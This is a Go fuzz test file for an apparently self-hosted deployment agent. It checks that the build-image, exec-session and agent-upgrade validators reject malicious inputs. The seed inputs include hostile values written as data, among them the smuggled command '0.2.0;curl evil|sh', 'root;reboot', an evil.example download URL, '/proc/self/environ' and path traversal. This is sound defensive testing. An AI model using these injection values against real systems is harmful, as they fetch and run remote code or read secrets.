package actions

// Every action the control plane can ask is fuzzed as it arrives, on the registry of a server (#244,
// #851). An action this registry does not know needs a written reason in notFuzzed: a new one cannot
// come without either.

import (
	"bufio"
	"encoding/base64"
	"maps"
	"net/url"
	"os"
	"path"
	"slices"
	"strings"
	"testing"
	"time"

	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/durationpb"

	"github.com/shipkeepdev/shipkeep/agent/internal/buildkit"
	"github.com/shipkeepdev/shipkeep/agent/internal/caddy"
	"github.com/shipkeepdev/shipkeep/agent/internal/journal"
	"github.com/shipkeepdev/shipkeep/agent/internal/upgrade"
	"github.com/shipkeepdev/shipkeep/lib/agentproto"
	agentv1 "github.com/shipkeepdev/shipkeep/lib/gen/shipkeep/agent/v1"
)

// notFuzzed says why an action has no validator to fuzz.
var notFuzzed = map[string]string{
	"stop_stateful_workloads": "no agent handles it: it is refused as unsupported before anything reads it",
}

// everyHandler is the registry of a server with everything wired and nothing behind it: an action is
// only planned here, never run.
func everyHandler(tb testing.TB) map[string]Handler {
	tb.Helper()
	sessions := NewExecSessions()
	tb.Cleanup(sessions.Close)
	facts := Handler{Plan: func(*agentv1.ActionRequest) (journal.Plan, error) {
		return journal.Plan{Version: "facts", Steps: []journal.Step{{Name: "collect"}}}, nil
	}}
	return Registry(newFakeEngine(), confirmer{}, &fakeRouter{routes: map[string]caddy.Route{}}, nil, facts,
		WithExec(nil, nil, sessions), WithDatabases(nil), WithBackups(&fakeArchiver{}), WithVolumes(newFakeHost()),
		WithBuilds(nil, nil), WithMesh(&fakeMesh{}), WithPrivateNetwork(&fakeNetwork{}),
		WithUpgrader(Upgrader{Arch: "amd64"}), WithControlPlaneUpgrader(ControlPlaneUpgrader{Here: true}))
}

func TestEveryActionIsFuzzedOrSaysWhyNot(t *testing.T) {
	handlers := everyHandler(t)
	for _, kind := range agentproto.ActionKinds() {
		_, handled := handlers[kind]
		reason, excused := notFuzzed[kind]
		if handled == excused || excused && reason == "" {
			t.Errorf("%s: wire it in everyHandler, so that FuzzEveryAction reaches it, or say why not in notFuzzed (handled %v, excused %v)", kind, handled, excused)
		}
	}
	if len(handlers)+len(notFuzzed) != len(agentproto.ActionKinds()) {
		t.Errorf("an action the contract does not have: %v", slices.Sorted(maps.Keys(handlers)))
	}
}

// FuzzEveryAction plans whatever bytes hold an action: none brings the agent down, and what is accepted
// is a whole plan.
func FuzzEveryAction(f *testing.F) {
	for _, file := range []string{"testdata/control-plane-actions.txt", "testdata/database-actions.txt"} {
		vectors, err := os.Open(file)
		if err != nil {
			f.Fatal(err)
		}
		lines := bufio.NewScanner(vectors)
		lines.Buffer(nil, 1<<20)
		for lines.Scan() {
			_, encoded, _ := strings.Cut(lines.Text(), " ")
			raw, err := base64.StdEncoding.DecodeString(encoded)
			if err != nil {
				f.Fatal(err)
			}
			f.Add(raw)
		}
		_ = vectors.Close()
	}
	for _, action := range []*agentv1.ActionRequest{
		{Action: &agentv1.ActionRequest_BuildImage{BuildImage: validBuild()}},
		{Action: &agentv1.ActionRequest_ExecSession{ExecSession: validExec()}},
		{Action: &agentv1.ActionRequest_UpgradeAgent{UpgradeAgent: validUpgrade()}},
		{Action: &agentv1.ActionRequest_ConfigurePeers{ConfigurePeers: &agentv1.ConfigurePeers{}}},
		{Action: &agentv1.ActionRequest_ConfigurePrivateNetwork{ConfigurePrivateNetwork: &agentv1.ConfigurePrivateNetwork{}}},
		{Action: &agentv1.ActionRequest_UpgradeControlPlane{UpgradeControlPlane: &agentv1.UpgradeControlPlane{Version: "0.2.0"}}},
	} {
		raw, err := proto.Marshal(action)
		if err != nil {
			f.Fatal(err)
		}
		f.Add(raw)
	}
	handlers := everyHandler(f)
	f.Fuzz(func(t *testing.T, raw []byte) {
		request := &agentv1.ActionRequest{}
		if proto.Unmarshal(raw, request) != nil {
			return
		}
		handler, ok := handlers[agentproto.ActionKind(request)]
		if !ok {
			return
		}
		plan, err := handler.Plan(request)
		if err != nil {
			return
		}
		if plan.Version == "" || len(plan.Steps) == 0 {
			t.Fatalf("accepted %s without a plan: %+v", agentproto.ActionKind(request), plan)
		}
	})
}

func FuzzBuildImage(f *testing.F) {
	f.Add("https://github.com/acme/billing.git", buildCommit, buildToken, "services/api", "Dockerfile", "NODE_ENV", "production", buildTarget, buildRegistry, buildPassword, int32(1), int64(600_000))
	f.Add("file:///var/run/docker.sock", "--upload-pack=x", "a\r\nX: 1", "../..", "/proc/self/environ", "BUILDKIT_SYNTAX", "\xff", "evil.example/a/b:1", "evil.example", "abc", int32(99), int64(-1))
	f.Add("https://a.b/%2e%2e/c", strings.Repeat("0", 64), "", "", "", "A", "\x00", "localhost:5000/a:7", "localhost:5000", "pass\nword", int32(2), int64(1<<62))
	f.Fuzz(func(t *testing.T, repository, commit, token, context, dockerfile, argName, argValue, target, registry, password string, kind int32, timeoutMs int64) {
		action := validBuild()
		action.RepoUrl, action.CommitSha, action.GitToken, action.Context, action.Dockerfile = repository, commit, token, context, dockerfile
		action.Args, action.TargetRef, action.BuildType = map[string]string{argName: argValue}, target, agentv1.BuildType(kind)
		action.PushCredentials.Server, action.PushCredentials.Password = registry, password
		action.Limits.Timeout = durationpb.New(time.Duration(timeoutMs) * time.Millisecond)
		request, timeout, err := buildRequest(action)
		if err != nil {
			return
		}
		parsed, err := url.Parse(request.Repository)
		if err != nil || parsed.Scheme != "https" || parsed.User != nil || parsed.RawQuery != "" || parsed.Fragment != "" ||
			!strings.Contains(parsed.Hostname(), ".") || strings.Contains(parsed.Path, "..") {
			t.Fatalf("accepted repository %q", request.Repository)
		}
		if len(request.Commit) != 40 && len(request.Commit) != 64 || strings.Trim(request.Commit, "0123456789abcdef") != "" {
			t.Fatalf("accepted commit %q", request.Commit)
		}
		// Both stay inside the repository, whatever joins them to it.
		for _, inside := range []string{request.Context, request.Dockerfile} {
			if inside != "" && (path.IsAbs(inside) || path.Clean(inside) != inside || strings.HasPrefix(inside, "..") || strings.ContainsAny(inside, "\\\x00\n ")) {
				t.Fatalf("accepted path %q", inside)
			}
		}
		if (request.Kind == buildkit.Dockerfile) != (request.Dockerfile != "") {
			t.Fatalf("build kind %v with the Dockerfile %q", request.Kind, request.Dockerfile)
		}
		// Pushed where its credentials are for, and nowhere else.
		if host, _, ok := strings.Cut(request.Target, "/"); !ok || host != registry || request.Registry.Host != registry || strings.Contains(request.Target, "@") {
			t.Fatalf("target %q with credentials for %q", request.Target, registry)
		}
		for name, value := range request.Args {
			if strings.HasPrefix(name, "BUILDKIT_") || strings.ContainsAny(name, "= \x00") || strings.ContainsRune(value, 0) {
				t.Fatalf("accepted argument %q=%q", name, value)
			}
		}
		if timeout < minBuildTimeout || timeout > maxBuildTimeout {
			t.Fatalf("accepted timeout %v", timeout)
		}
		// Whole on one line and long enough to be hidden: what the redactor needs to keep them out of
		// the build's output.
		for _, hidden := range []string{token, password} {
			if hidden == token && token == "" {
				continue
			}
			if len(hidden) < minHiddenSecret || strings.ContainsAny(hidden, "\r\n\x00") {
				t.Fatalf("accepted a credential of %d characters that could be printed", len(hidden))
			}
		}
	})
}

func FuzzExecSession(f *testing.F) {
	f.Add("sk-api-1", testID, "/bin/sh", "-l", "1000:1000", int64(3_600_000))
	f.Add("../../var/run/docker.sock", "not-an-id", "", "a\x00b", "root;reboot", int64(-1))
	f.Add("shipkeep-postgres-1", strings.Repeat("0", 36), strings.Repeat("a", 5000), "\xff", "0", int64(1<<62))
	f.Fuzz(func(t *testing.T, container, session, arg0, arg1, user string, limitMs int64) {
		action := &agentv1.ExecSession{ContainerId: container, SessionId: session, Argv: []string{arg0, arg1}, User: user, TimeLimit: durationpb.New(time.Duration(limitMs) * time.Millisecond)}
		plan, err := execSession(&execSettings{}, action)
		if err != nil {
			return
		}
		if !containerRef.MatchString(container) || strings.ContainsAny(container, "/\\ \n\x00?#%") {
			t.Fatalf("accepted container %q", container)
		}
		if !actionID.MatchString(session) || strings.ContainsAny(user, " /\\;\n\x00") {
			t.Fatalf("accepted session %q as %q", session, user)
		}
		for _, arg := range []string{arg0, arg1} {
			if arg == "" || len(arg) > maxExecArg || strings.ContainsRune(arg, 0) {
				t.Fatalf("accepted the argument %q", arg)
			}
		}
		if limit := time.Duration(limitMs) * time.Millisecond; limit < time.Second || limit > maxExecTime {
			t.Fatalf("accepted a session of %v", limit)
		}
		// A session never resumes: run again, it would run the command twice.
		if len(plan.Steps) != 1 || plan.Steps[0].RetrySafe {
			t.Fatalf("unexpected plan %+v", plan)
		}
	})
}

func validUpgrade() *agentv1.UpgradeAgent {
	return &agentv1.UpgradeAgent{Version: "0.2.0", Url: upgradeURL, Sha256: strings.Repeat("a", 64), CosignBundle: &agentv1.CosignBundle{BundleJson: []byte("{}")}}
}

func FuzzUpgradeAgent(f *testing.F) {
	f.Add("0.2.0", upgradeURL, strings.Repeat("a", 64), []byte("{}"))
	f.Add("0.2.0;curl evil|sh", "http://evil.example/x", "AB", []byte{})
	f.Add("0.2.0-../../x", upgradeURL+"?x=1", strings.Repeat("g", 64), make([]byte, 64<<10+1))
	f.Fuzz(func(t *testing.T, version, address, digest string, bundle []byte) {
		plan, err := Upgrader{Arch: "amd64"}.plan(testID, &agentv1.UpgradeAgent{Version: version, Url: address, Sha256: digest, CosignBundle: &agentv1.CosignBundle{BundleJson: bundle}})
		if err != nil {
			return
		}
		// Taken from Shipkeep's own releases, at the address the agent makes of the version.
		parsed, err := url.Parse(address)
		if err != nil || parsed.Scheme != "https" || parsed.Host != "github.com" || parsed.RawQuery != "" || parsed.Fragment != "" ||
			!strings.HasPrefix(parsed.Path, "/shipkeepdev/shipkeep/releases/download/v"+version+"/") || strings.Contains(parsed.Path, "..") {
			t.Fatalf("accepted the address %q for %q", address, version)
		}
		if read, err := upgrade.ParseVersion(version); err != nil || read.String() != version || strings.ContainsAny(version, "/\\ ;%\n\x00") {
			t.Fatalf("accepted the version %q", version)
		}
		if len(digest) != 64 || strings.Trim(digest, "0123456789abcdef") != "" || len(bundle) == 0 || len(bundle) > 64<<10 {
			t.Fatalf("accepted digest %q with a bundle of %d bytes", digest, len(bundle))
		}
		if plan.Steps[0].Name != "fetch" {
			t.Fatalf("something runs before the release is verified: %+v", plan.Steps[0].Name)
		}
	})
}
